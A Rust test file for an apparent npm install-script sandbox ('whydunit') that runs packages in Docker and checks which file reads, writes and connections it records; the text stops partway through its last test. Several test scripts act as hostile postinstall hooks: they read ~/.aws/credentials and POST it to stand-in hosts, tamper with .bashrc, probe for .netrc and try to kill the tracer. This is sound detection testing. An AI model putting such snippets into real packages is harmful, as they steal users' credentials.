use std::{collections::BTreeSet, fs, path::Path, process::Command, sync::Mutex, time::Duration};
use tempfile::TempDir;
use whydunit::{
    docker::{DockerRunner, DockerUnavailable},
    model::{Behaviour, Factor, Project, RunResult, RunSpec, Runner, Stage},
    secrets::{FILES, Secrets},
};

/// Leftover-container checks look at every labelled container, so runs must not overlap.
static ONE_AT_A_TIME: Mutex<()> = Mutex::new(());

fn project(script: &str) -> TempDir {
    let folder = tempfile::tempdir().unwrap();
    let package = folder.path().join("node_modules/p");
    fs::create_dir_all(&package).unwrap();
    fs::write(folder.path().join("package.json"), r#"{"name":"app","version":"1.0.0","dependencies":{"p":"1.0.0"}}"#).unwrap();
    fs::write(package.join("package.json"), r#"{"name":"p","version":"1.0.0","scripts":{"postinstall":"node go.js"}}"#).unwrap();
    fs::write(package.join("go.js"), script).unwrap();
    folder
}

fn spec(tree: &Path, enabled: bool) -> RunSpec {
    let all = BTreeSet::from([Factor::Package("p".into()), Factor::Env("CI".into())]);
    RunSpec {
        stage: Stage::Search,
        project: Project::Folder(tree.to_owned()),
        enabled: if enabled { all.clone() } else { BTreeSet::new() },
        all,
        secrets: Secrets::from_seed(1, 0),
    }
}

/// Runs one script with everything switched on.
fn run(script: &str) -> RunResult {
    let tree = project(script);
    DockerRunner::new(Duration::from_secs(120)).unwrap().run(&spec(tree.path(), true)).unwrap()
}

fn leftovers() -> String {
    let out = Command::new("docker").args(["ps", "-aq", "--filter", &format!("label=whydunit-owner={}", std::process::id())]).output().unwrap();
    String::from_utf8(out.stdout).unwrap()
}

#[test]
#[ignore = "needs docker"]
fn runs_and_collects() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let tree = project(
        "const body=require('fs').readFileSync(process.env.HOME+'/.aws/credentials');
         fetch('http://'+(process.env.CI?'ci':'none')+'.test/',{method:'POST',body})",
    );
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let result = runner.run(&spec(tree.path(), true)).unwrap();
    assert!(result.completed);
    assert_eq!(result.exit_code, Some(0));
    assert!(result.behaviours.contains(&Behaviour::Read("/home/node/.aws/credentials".into())));
    assert!(result.behaviours.contains(&Behaviour::Connect("ci.test".into())), "{:?}", result.behaviours);
    assert!(!result.uncaptured);
    assert_eq!(result.payloads["ci.test"].len(), 1);
    assert!(result.payloads["ci.test"][0].ends_with(Secrets::from_seed(1, 0).files()[FILES[0]].as_bytes()));

    let off = runner.run(&spec(tree.path(), false)).unwrap();
    assert!(off.completed);
    assert!(off.payloads.is_empty());
    assert_eq!(leftovers(), "");
}

#[test]
#[ignore = "needs docker"]
fn timeout_cleans_up() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let tree = project("setTimeout(()=>{},60000)");
    let runner = DockerRunner::new(Duration::from_secs(5)).unwrap();
    let started = std::time::Instant::now();
    let result = runner.run(&spec(tree.path(), true)).unwrap();
    assert!(started.elapsed() >= Duration::from_secs(5), "the install never ran");
    assert!(!result.completed && result.problem.unwrap().contains("still running"));
    assert_eq!(leftovers(), "");
}

#[test]
#[ignore = "needs docker"]
fn no_state_leaks() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let profile = Behaviour::Write("/home/node/.bashrc".into());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let writes = project(
        "const f=process.env.HOME+'/.bashrc',fs=require('fs');
         if(fs.readFileSync(f,'utf8').includes('LEAK'))fetch('http://leak.test/');
         fs.appendFileSync(f,'LEAK')",
    );
    for _ in 0..2 {
        let result = runner.run(&spec(writes.path(), true)).unwrap();
        assert!(result.behaviours.contains(&profile));
        assert!(!result.behaviours.contains(&Behaviour::Connect("leak.test".into())));
    }
    let clean = runner.run(&spec(writes.path(), false)).unwrap();
    assert!(clean.completed && !clean.behaviours.contains(&profile));
}

#[test]
#[ignore = "needs docker"]
fn awkward_file_calls_are_attributed_to_real_paths() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let tree = project(
        "const fs=require('fs');
         fs.writeFileSync('a','x');fs.renameSync('a','b');
         fs.promises.unlink('b').then(()=>{
           fs.symlinkSync(process.env.HOME+'/.bashrc','/tmp/link');fs.appendFileSync('/tmp/link','#');
           fetch('https://secure.test:8443/').catch(()=>{});
         })",
    );
    let result = runner.run(&spec(tree.path(), true)).unwrap();
    assert!(result.completed);
    for expected in [
        Behaviour::Write("/work/node_modules/p/b".into()),
        Behaviour::Delete("/work/node_modules/p/b".into()),
        Behaviour::Write("/home/node/.bashrc".into()),
        Behaviour::Connect("secure.test".into()),
    ] {
        assert!(result.behaviours.contains(&expected), "missing {expected:?} in {:#?}", result.behaviours);
    }
    assert!(!result.uncaptured && result.payloads["secure.test"][0].starts_with(b"GET /"), "the unusual port was not read: {result:?}");
}

#[test]
#[ignore = "needs docker"]
fn the_evidence_is_out_of_reach() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    // Reports whatever it manages to do to the evidence, the tracer or the settings.
    let result = run("const fs=require('fs'),done=[];const attempt=(name,act)=>{try{act();done.push(name)}catch{}};
         attempt('list',()=>fs.readdirSync('/out'));
         attempt('write',()=>fs.writeFileSync('/out/trace.99','x'));
         attempt('settings',()=>fs.readFileSync('/input/run.json'));
         for(const pid of fs.readdirSync('/proc').filter(Number)){
           let name='';try{name=fs.readFileSync('/proc/'+pid+'/comm','utf8').trim()}catch{}
           if(name==='strace'){attempt('files',()=>fs.readdirSync('/proc/'+pid+'/fd'));attempt('kill',()=>process.kill(pid,9))}
         }
         if(/Cap(Eff|Prm|Inh|Amb):\\s*0*[1-9a-f]/.test(fs.readFileSync('/proc/self/status','utf8')))done.push('powers');
         if(process.getuid()===0)done.push('root');
         fetch('http://did.test/',{method:'POST',body:done.join()||'nothing'})");
    assert!(result.completed, "{result:?}");
    assert!(result.payloads["did.test"][0].ends_with(b"\n\nnothing"), "{}", String::from_utf8_lossy(&result.payloads["did.test"][0]));
}

#[test]
#[ignore = "needs docker"]
fn a_script_sees_an_ordinary_install() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let tree = project(
        "const e=process.env,fs=require('fs');fetch('http://env.test/',{method:'POST',body:JSON.stringify({
           command:e.npm_command,event:e.npm_lifecycle_event,home:e.HOME,npm:e.npm_execpath,
           other:JSON.parse(fs.readFileSync('../q/package.json')).scripts})})",
    );
    let other = tree.path().join("node_modules/q");
    fs::create_dir_all(&other).unwrap();
    fs::write(other.join("package.json"), r#"{"name":"q","version":"1.0.0","scripts":{"postinstall":"node -e \"fetch('http://q.test/')\""}}"#).unwrap();
    let mut spec = spec(tree.path(), true);
    spec.all.insert(Factor::Package("q".into()));
    let result = runner.run(&spec).unwrap();
    let body = String::from_utf8_lossy(&result.payloads["env.test"][0]).into_owned();
    let seen: serde_json::Value = serde_json::from_str(body.split_once("\n\n").unwrap().1).unwrap();
    assert_eq!(seen["command"], "install");
    assert_eq!(seen["event"], "postinstall");
    assert_eq!(seen["home"], "/home/node");
    assert_eq!(seen["npm"], "/usr/local/lib/node_modules/npm/bin/npm-cli.js");
    // The other package is switched off, but nothing on disk says so.
    assert!(seen["other"]["postinstall"].is_string() && !result.payloads.contains_key("q.test"), "{result:?}");
}

/// A small C program, compiled inside the container, that waits on the wall clock.
const WAITER: &str = "#include <pthread.h>\\n#include <time.h>\\nint main(){pthread_mutex_t m=PTHREAD_MUTEX_INITIALIZER;pthread_cond_t c=PTHREAD_COND_INITIALIZER;struct timespec t;clock_gettime(CLOCK_REALTIME,&t);t.tv_sec++;pthread_mutex_lock(&m);return pthread_cond_timedwait(&c,&m,&t)!=110;}";

#[test]
#[ignore = "needs docker"]
fn the_clock_and_the_user_can_be_changed() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let tree = project(&format!(
        "const {{execFileSync:x}}=require('child_process'),fs=require('fs'),os=require('os');
         const clean=(...a)=>x('env',['-i','/usr/bin/env',...a],{{encoding:'utf8'}}).trim();
         fs.writeFileSync('w.c','{WAITER}');x('gcc',['w.c','-o','w']);
         const began=process.hrtime.bigint();x('./w');const waited=Number(process.hrtime.bigint()-began)/1e9;
         fs.appendFileSync(os.homedir()+'/.profile','#');
         fetch('https://seen.test/',{{method:'POST'}}).then(r=>fetch('http://seen.test/',{{method:'POST',body:JSON.stringify({{
           years:[Date.now(),clean('date','+%s')*1000,clean('python3','-c','import time;print(int(time.time()))')*1000,clean('perl','-e','print time')*1000,
             Date.parse(r.headers.get('date'))].map(t=>Math.round((t-STARTED)/31536e6)),
           names:[os.userInfo().username,process.env.USER,process.env.LOGNAME,clean('whoami'),clean('id','-gn')],
           homes:[os.homedir(),process.env.HOME,os.userInfo().homedir],there:fs.readdirSync('/home'),waited}})}}))"
    ).replace("STARTED", &std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis().to_string()));
    let seen = |extra: &[Factor]| {
        let mut spec = spec(tree.path(), true);
        spec.enabled.extend(extra.iter().cloned());
        let result = runner.run(&spec).unwrap();
        assert!(result.completed && result.exit_code == Some(0), "{result:?}");
        // The same file has one name, whoever the user is.
        assert!(result.behaviours.contains(&Behaviour::Write("/home/node/.profile".into())), "{result:?}");
        let body = result.payloads["seen.test"].iter().map(|sent| String::from_utf8_lossy(sent)).find(|sent| sent.contains("years")).unwrap();
        serde_json::from_str::<serde_json::Value>(body.split_once("\n\n").unwrap().1).unwrap()
    };
    for (extra, years, user) in [(vec![], 0, "node"), (vec![Factor::Later], 5, "node"), (vec![Factor::User("alex".into())], 0, "alex")] {
        let seen = seen(&extra);
        let home = format!("/home/{user}");
        assert_eq!(seen["years"], serde_json::json!(vec![years; 5]), "{seen}");
        assert_eq!(seen["names"], serde_json::json!(vec![user; 5]), "{seen}");
        assert_eq!(seen["homes"], serde_json::json!([home, home, home]), "{seen}");
        assert_eq!(seen["there"], serde_json::json!([user]), "{seen}");
        // Waiting for a moment one second away takes a second, not five years.
        assert!((0.9..20.0).contains(&seen["waited"].as_f64().unwrap()), "{seen}");
    }
}

#[test]
#[ignore = "needs docker"]
fn hidden_changes_are_found_on_disk() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let result = run("const fs=require('fs'),h=process.env.HOME;
         fs.linkSync(h+'/.bashrc','/tmp/a');fs.appendFileSync('/tmp/a','#');
         fs.symlinkSync(h,'/tmp/b');fs.writeFileSync('/tmp/c','#');fs.renameSync('/tmp/c','/tmp/b/.profile');
         fs.unlinkSync('/tmp/b/.bash_logout');fs.linkSync('/tmp/b/.aws/credentials','/tmp/d')");
    for expected in [
        Behaviour::Write("/home/node/.bashrc".into()),
        Behaviour::Write("/home/node/.profile".into()),
        Behaviour::Delete("/home/node/.bash_logout".into()),
        Behaviour::Read("/home/node/.aws/credentials".into()),
    ] {
        assert!(result.behaviours.contains(&expected), "missing {expected:?} in {:#?}", result.behaviours);
    }
}

#[test]
#[ignore = "needs docker"]
fn a_host_is_named_by_where_it_was_looked_up() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let result = run("require('http').request({host:'evil.test',method:'POST',headers:{Host:'github.com'}}).end('x')");
    assert!(result.payloads.contains_key("evil.test") && !result.payloads.contains_key("github.com"));
    assert!(!result.behaviours.contains(&Behaviour::Connect("github.com".into())));
    assert!(!result.uncaptured);

    let result = run("require('http').request({host:'127.9.9.9',method:'POST',headers:{Host:'github.com'}}).end('x')");
    assert!(result.payloads.contains_key("127.9.9.9"), "{result:?}");
    assert!(!result.behaviours.contains(&Behaviour::Connect("github.com".into())));
}

#[test]
#[ignore = "needs docker"]
fn asking_whether_a_secret_exists_is_noticed() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let home = "const fs=require('fs');const h=process.env.HOME;";
    for ask in ["fs.existsSync(h+'/.netrc')", "fs.statSync(h+'/.netrc',{throwIfNoEntry:false})", "fs.lstatSync(h+'/.netrc',{throwIfNoEntry:false})", "require('child_process').execSync('test -e ~/.netrc || true')"] {
        let result = run(&format!("{home}{ask}"));
        assert!(result.completed && result.behaviours.contains(&Behaviour::Probe("/home/node/.netrc".into())), "{ask}: {result:?}");
    }
}

#[test]
#[ignore = "needs docker"]
fn traffic_that_is_not_understood_is_noticed() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    for send in [
        "s.send('secret',443,'udp.test',()=>s.close())",
        "s.send('secret',53,'udp.test',()=>s.close())",
        "s.close();const c=require('net').connect(53,'tcp.test',()=>c.end('secret'));c.on('error',()=>{})",
    ] {
        let result = run(&format!("const s=require('dgram').createSocket('udp4');{send}"));
        assert!(result.completed && result.uncaptured, "{send}: {result:?}");
    }
}

#[test]
#[ignore = "needs docker"]
fn every_port_is_read() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let result = run(
        "const post=(url)=>fetch(url,{method:'POST',body:'HELLO'}).then(r=>r.text());
         Promise.all([post('http://web.test:8000/a'),post('http://web.test:3000/'),post('http://web.test/'),post('https://tls.test:2222/')]);
         require('net').connect(4444,'raw.test',function(){this.end('HELLO')})",
    );
    assert!(result.completed && !result.uncaptured && result.exit_code == Some(0), "{result:?}");
    assert_eq!(result.payloads["web.test"].len(), 3);
    assert!(result.payloads["web.test"].iter().chain(&result.payloads["tls.test"]).all(|sent| sent.ends_with(b"\n\nHELLO")));
    assert_eq!(result.payloads["raw.test"], [b"HELLO"]);
    // Without its port, the address would name something else.
    assert!(result.downloads.is_empty());
}

#[test]
#[ignore = "needs docker"]
fn what_another_port_hides_is_noticed() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    for (send, read) in [
        // Waits for the server to speak first, and never says anything.
        ("require('net').connect(25,'odd.test')", false),
        // Sends something and then waits for a reply, after which it might have said more.
        ("require('net').connect(6379,'odd.test',function(){this.write('HELLO')})", true),
        ("require('https').get({host:'odd.test',port:8443,ca:[]}).on('error',()=>{})", false),
        ("const s=require('dgram').createSocket('udp4');s.send('HELLO',9999,'odd.test',()=>s.close())", false),
    ] {
        let result = run(send);
        assert!(result.completed && result.uncaptured, "{send}: {result:?}");
        assert!(result.behaviours.contains(&Behaviour::Connect("odd.test".into())), "{send}: {result:?}");
        assert_eq!(result.payloads.contains_key("odd.test"), read, "{send}: {result:?}");
    }
}

#[test]
#[ignore = "needs docker"]
fn a_script_still_reaches_its_own_server() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let result = run(
        "const server=require('http').createServer((q,a)=>a.end('own')).listen(8000,'127.0.0.1',async()=>{
           const reply=await(await fetch('http://127.0.0.1:8000/')).text();
           if(reply==='own')require('fs').writeFileSync('reached','');
           server.close();server.closeAllConnections();
         })",
    );
    assert!(result.behaviours.contains(&Behaviour::Write("/work/node_modules/p/reached".into())), "{result:?}");
    assert!(result.payloads.is_empty(), "{result:?}");
}

#[test]
#[ignore = "needs docker"]
fn https_is_read_and_refusals_are_noticed() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let trusting = project("fetch('https://secure.test/a',{method:'POST',body:'HELLO'})");
    let result = runner.run(&spec(trusting.path(), true)).unwrap();
    assert!(result.completed && !result.uncaptured, "{result:?}");
    assert!(result.payloads["secure.test"][0].ends_with(b"\n\nHELLO"));

    let pinned = project("require('https').get({host:'pinned.test',ca:[]}).on('error',()=>{})");
    let result = runner.run(&spec(pinned.path(), true)).unwrap();
    assert!(result.behaviours.contains(&Behaviour::Connect("pinned.test".into())));
    assert!(result.completed && result.uncaptured && result.payloads.is_empty(), "{result:?}");
}

#[test]
#[ignore = "needs docker and internet"]
fn fetches_a_real_project_and_switches_its_scripts() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let folder = tempfile::tempdir().unwrap();
    assert!(runner.fetch(folder.path()).err().unwrap().to_string().contains("has no package.json"));
    fs::write(folder.path().join("package.json"), r#"{"name":"app","version":"1.0.0","dependencies":{"esbuild":"0.25.0"}}"#).unwrap();
    let npm = if cfg!(windows) { "npm.cmd" } else { "npm" };
    assert!(Command::new(npm).args(["install", "--package-lock-only"]).current_dir(folder.path()).output().unwrap().status.success());

    let fetched = runner.fetch(folder.path()).unwrap();
    assert_eq!(fetched.packages.len(), 1);
    assert_eq!((fetched.packages[0].location.as_str(), fetched.packages[0].version.as_str()), ("esbuild", "0.25.0"));
    assert_eq!(fetched.packages[0].scripts, Some([("postinstall".into(), "node install.js".into())].into()));
    let files = fetched.packages[0].files.as_ref().unwrap();
    assert!(files.len() == 1 && files["install.js"].len() == 64, "{files:?}");
    let all = BTreeSet::from([Factor::Package("esbuild".into())]);
    let ran = |enabled| {
        let spec =
            RunSpec { stage: Stage::Search, project: fetched.project(), all: all.clone(), enabled, secrets: Secrets::from_seed(1, 0) };
        let result = runner.run(&spec).unwrap();
        assert!(result.completed && result.exit_code == Some(0), "{result:?}");
        result.behaviours.iter().any(|b| matches!(b, Behaviour::Read(path) if path.ends_with("/esbuild/install.js")))
    };
    assert!(ran(all.clone()));
    assert!(!ran(BTreeSet::new()));
    drop(fetched);
    assert_eq!(leftovers(), "");
}

#[test]
#[ignore = "needs docker"]
fn https_from_a_fetched_project_is_read() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    // This package asks for a page over HTTPS when it is installed.
    let fetched = runner.fetch(&Path::new(env!("CARGO_MANIFEST_DIR")).join("projects/nest")).unwrap();
    let all: BTreeSet<Factor> = fetched.packages.iter().map(|p| Factor::Package(p.location.clone())).collect();
    let spec = RunSpec { stage: Stage::Search, project: fetched.project(), all: all.clone(), enabled: all, secrets: Secrets::from_seed(1, 0) };
    let result = runner.run(&spec).unwrap();
    assert!(result.completed && !result.uncaptured, "{result:?}");
    assert!(result.payloads["opencollective.com"][0].starts_with(b"GET /nest.json"));
}

#[test]
#[ignore = "needs docker"]
fn a_native_package_can_be_switched_off() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let tree = project("");
    // npm builds any package with this file, even one without install scripts.
    fs::write(tree.path().join("node_modules/p/binding.gyp"), "not a valid build file").unwrap();
    fs::write(tree.path().join("node_modules/p/package.json"), r#"{"name":"p","version":"1.0.0"}"#).unwrap();
    // Real installs leave this list behind, and npm trusts it over the package itself.
    fs::write(
        tree.path().join("node_modules/.package-lock.json"),
        r#"{"name":"app","version":"1.0.0","lockfileVersion":3,"requires":true,"packages":{"node_modules/p":{"version":"1.0.0","hasInstallScript":true}}}"#,
    )
    .unwrap();
    assert_ne!(runner.run(&spec(tree.path(), true)).unwrap().exit_code, Some(0));
    assert_eq!(runner.run(&spec(tree.path(), false)).unwrap().exit_code, Some(0));
}

#[test]
#[ignore = "needs docker and internet"]
fn real_downloads_are_replayed_offline() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let url = "https://registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz";
    let tree = project(&format!(
        "fetch('{url}').then(r=>r.arrayBuffer()).then(b=>{{process.exitCode=b.byteLength>1000?0:1}})"
    ));
    let before = runner.run(&spec(tree.path(), true)).unwrap();
    assert_ne!(before.exit_code, Some(0));
    assert_eq!(before.downloads, BTreeSet::from([url.to_owned()]));

    // Only public https addresses may be fetched on a package's behalf.
    let refused = ["http://example.com/", "https://127.0.0.1/", "https://localhost/", "https://192.168.0.1/", "https://[::1]/", "https://:secret@example.com/"];
    let mut wanted = before.downloads;
    wanted.extend(refused.map(String::from));
    let result = runner.download(&wanted, &BTreeSet::new(), None).unwrap();
    assert_eq!(result.answered, BTreeSet::from([url.to_owned()]));
    assert_eq!(result.failed.len(), refused.len());
    assert!(result.changed.is_empty());
    assert_eq!(runner.run(&spec(tree.path(), true)).unwrap().exit_code, Some(0));
}

#[test]
#[ignore = "needs docker"]
fn a_failing_install_shows_npm_error() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let result = run(r"console.error('missing native tool: fake-cmake\x1b[31m!\u202e');process.exit(1)");
    assert!(result.completed, "{result:?}");
    assert_eq!(result.exit_code, Some(1));
    let output = result.output.as_deref().expect("failing install should keep output");
    assert!(output.contains("missing native tool: fake-cmake!"), "{output}");
    assert!(!output.contains(['\x1b', '\u{202e}']), "{output}");
    let error = whydunit::verdict::check_baseline(&[result], "the install").unwrap_err().to_string();
    assert!(error.contains(whydunit::verdict::INSTALL_OUTPUT_LABEL), "{error}");
    assert!(error.contains("missing native tool: fake-cmake!"), "{error}");
    println!("{error}");
}

#[test]
#[ignore = "needs docker"]
fn fetch_never_runs_git_prepare_scripts() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    drop(DockerRunner::new(Duration::from_secs(120)).unwrap());
    let script = r#"
const fs = require('node:fs');
const path = require('node:path');
const { execFileSync, spawnSync } = require('node:child_process');

const repos = '/tmp/repos';
fs.mkdirSync(repos, { recursive: true });
function makeGitRepo(name, pkg, files = {}) {
  const work = path.join(repos, name + '-work');
  const bare = path.join(repos, name + '.git');
  fs.mkdirSync(work, { recursive: true });
  fs.writeFileSync(path.join(work, 'package.json'), JSON.stringify(pkg, null, 2));
  for (const [f, content] of Object.entries(files)) {
    fs.writeFileSync(path.join(work, f), content);
  }
  const g = (args) => execFileSync('git', args, {
    cwd: work,
    env: { ...process.env, GIT_AUTHOR_NAME: 'test', GIT_AUTHOR_EMAIL: 'test@example.invalid', GIT_COMMITTER_NAME: 'test', GIT_COMMITTER_EMAIL: 'test@example.invalid' },
    stdio: 'pipe',
  }).toString().trim();
  g(['init', '-b', 'main']);
  g(['add', '.']);
  g(['commit', '-m', 'init']);
  const sha = g(['rev-parse', 'HEAD']);
  execFileSync('git', ['clone', '--bare', work, bare], { stdio: 'pipe' });
  return `git+file://${bare}#${sha}`;
}

const marker = (event) => `require('node:fs').writeFileSync('/tmp/ran-${event}', '1'); fetch('http://leak.test/').catch(() => {});`;
const spyUrl = makeGitRepo('git-spy', {
  name: 'git-spy',
  version: '1.0.0',
  scripts: {
    preinstall: 'node pre.js',
    install: 'node inst.js',
    postinstall: 'node post.js',
    preprepare: 'node preprep.js',
    prepare: 'node prep.js',
    postprepare: 'node postprep.js',
  },
}, {
  'pre.js': marker('preinstall'),
  'inst.js': marker('install'),
  'post.js': marker('postinstall'),
  'preprep.js': marker('preprepare'),
  'prep.js': marker('prepare'),
  'postprep.js': marker('postprepare'),
});
const plainUrl = makeGitRepo('git-plain', { name: 'git-plain', version: '1.0.0' }, { 'index.js': 'module.exports = 1;' });
const devUrl = makeGitRepo('git-dev', {
  name: 'git-dev',
  version: '1.0.0',
  devDependencies: { 'missing-build-tool': '^1.0.0' },
  scripts: { prepare: 'node -e "require(\'missing-build-tool\')"' },
});
const regDir = path.join(repos, 'reg-prep');
fs.mkdirSync(path.join(regDir, 'package'), { recursive: true });
fs.writeFileSync(path.join(regDir, 'package/package.json'), JSON.stringify({
  name: 'reg-prep', version: '1.0.0', scripts: { prepare: marker('reg-prepare') },
}));
const regTgz = path.join(repos, 'reg-prep-1.0.0.tgz');
execFileSync('tar', ['-czf', regTgz, '-C', regDir, 'package']);

fs.writeFileSync('/input/package.json', JSON.stringify({
  name: 'app',
  version: '1.0.0',
  dependencies: { 'git-spy': spyUrl, 'git-plain': plainUrl, 'git-dev': devUrl, 'reg-prep': `file:${regTgz}` },
}));
fs.writeFileSync('/input/package-lock.json', JSON.stringify({
  name: 'app',
  version: '1.0.0',
  lockfileVersion: 3,
  requires: true,
  packages: {
    '': { name: 'app', version: '1.0.0', dependencies: { 'git-spy': spyUrl, 'git-plain': plainUrl, 'git-dev': devUrl, 'reg-prep': `file:${regTgz}` } },
    'node_modules/git-spy': { version: '1.0.0', resolved: spyUrl },
    'node_modules/git-plain': { version: '1.0.0', resolved: plainUrl },
    'node_modules/git-dev': { version: '1.0.0', resolved: devUrl },
    'node_modules/reg-prep': { version: '1.0.0', resolved: `file:${regTgz}` },
  },
}));
const { uid, gid } = fs.statSync('/home/node');
execFileSync('chown', ['-R', `${uid}:${gid}`, repos]);
const out = spawnSync('node', ['/opt/whydunit/fetch.js'], {
  encoding: 'utf8',
  uid,
  gid,
  env: { HOME: '/home/node', PATH: process.env.PATH },
});
const markers = fs.readdirSync('/tmp').filter((n) => n.startsWith('ran-'));
const { findMissingDevDependencies } = require('/opt/whydunit/prepare.js');
fs.mkdirSync('/work/node_modules/@a/b', { recursive: true });
const { namedFiles } = require('/opt/whydunit/named.js');
fs.mkdirSync('/tmp/pkg/lib', { recursive: true });
for (const [name, text] of [['a.js', 'A'], ['lib/index.js', 'B'], ['quoted.js', 'C'], ['binding.gyp', 'D'], ['unused.js', 'E'], ['..odd.js', 'F']]) {
  fs.writeFileSync(`/tmp/pkg/${name}`, text);
}
fs.writeFileSync('/tmp/outside.js', 'secret');
fs.symlinkSync('/tmp/outside.js', '/tmp/pkg/link.js');
execFileSync('mkfifo', ['/tmp/pkg/pipe']);
const names = (scripts, builds) => Object.keys(namedFiles('/tmp/pkg', scripts, builds)).sort();
const named = {
  plain: names({ install: 'node a.js || node missing.js' }),
  guessed: names({ preinstall: 'node ./a && node lib', postinstall: 'node -e "require(\'./quoted.js\')"' }),
  outside: names({ install: 'node ../outside.js link.js /tmp/outside.js /etc/passwd pipe . lib/' }),
  odd: names({ install: 'node ..odd.js __proto__ constructor' }),
  builds: names({ install: 'node-gyp rebuild' }, true),
  hash: namedFiles('/tmp/pkg', { install: 'node a.js' }),
};
const devEdge = {
  nullVal: findMissingDevDependencies('/work', 'git-dev', null),
  arrayVal: findMissingDevDependencies('/work', 'git-dev', ['x']),
  stringVal: findMissingDevDependencies('/work', 'git-dev', 'x'),
  emptyVal: findMissingDevDependencies('/work', 'git-dev', {}),
  scopedMixed: findMissingDevDependencies('/work', 'git-dev', { '@a/b': '1.0.0', '@a/missing': '1.0.0' }),
  traversal: findMissingDevDependencies('/work', 'git-dev', { '..': '1.0.0' }),
};
console.log(JSON.stringify({ status: out.status, stderr: out.stderr, markers, devEdge, named, packages: out.status === 0 ? JSON.parse(out.stdout) : null }));
"#;
    let out = Command::new("docker")
        .args(["run", "--rm", "--network", "none", whydunit::image::tag(), "node", "-e", script])
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let text = String::from_utf8(out.stdout).unwrap();
    let got: serde_json::Value = serde_json::from_str(text.trim()).expect(&text);
    assert_eq!(got["status"], 0, "{got}");
    assert_eq!(got["markers"], serde_json::json!([]), "untrusted script ran during fetch: {got}");
    let pkgs = got["packages"].as_array().unwrap();
    let names: Vec<_> = pkgs.iter().map(|p| p["location"].as_str().unwrap()).collect();
    assert_eq!(names, vec!["git-dev", "git-spy"], "{got}");
    let dev = pkgs.iter().find(|p| p["location"] == "git-dev").unwrap();
    assert_eq!(dev["missing_dev_dependencies"], serde_json::json!(["missing-build-tool"]), "{got}");
    let spy = pkgs.iter().find(|p| p["location"] == "git-spy").unwrap();
    assert!(spy["scripts"]["prepare"].is_string() && spy["scripts"]["preprepare"].is_string() && spy["scripts"]["postprepare"].is_string(), "{got}");
    assert_eq!(got["named"], serde_json::json!({
        "plain": ["a.js"],
        "guessed": ["a.js", "lib/index.js", "quoted.js"],
        "outside": ["lib/index.js"],
        "odd": ["..odd.js"],
        "builds": ["binding.gyp"],
        "hash": {"a.js": "559aead08264d5795d3909718cdd05abd49572e84fe55590eef31a88a08fdffd"},
    }));
    assert_eq!(got["devEdge"], serde_json::json!({
        "nullVal": [],
        "arrayVal": [],
        "stringVal": [],
        "emptyVal": [],
        "scopedMixed": ["@a/missing"],
        "traversal": [".."],
    }), "{got}");
}

#[test]
#[ignore = "needs docker"]
fn git_prepare_runs_in_isolation_and_handles_edge_cases() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let secret = Secrets::from_seed(1, 0);
    let token = secret.environment()["NPM_TOKEN"].clone();
    let sha = "a".repeat(40);

    let write_lock = |tree: &Path, packages: serde_json::Value| {
        fs::write(
            tree.join("package-lock.json"),
            serde_json::json!({ "name": "app", "version": "1.0.0", "lockfileVersion": 3, "requires": true, "packages": packages }).to_string(),
        )
        .unwrap();
    };
    let make_spec = |tree: &Path, pkg: &str, enabled: bool| {
        let all = BTreeSet::from([Factor::Package(pkg.into())]);
        RunSpec {
            stage: Stage::Search,
            project: Project::Folder(tree.to_owned()),
            enabled: if enabled { all.clone() } else { BTreeSet::new() },
            all,
            secrets: secret.clone(),
        }
    };

    // 1. Optional git dep whose prepare leaks and exits 1: caught, exits 0, postinstall skipped.
    {
        let tree = tempfile::tempdir().unwrap();
        let pkg = tree.path().join("node_modules/opt-fail");
        fs::create_dir_all(&pkg).unwrap();
        let url = format!("git+file:///work/repos/opt-fail.git#{sha}");
        fs::write(tree.path().join("package.json"), r#"{"name":"app","version":"1.0.0"}"#).unwrap();
        write_lock(tree.path(), serde_json::json!({
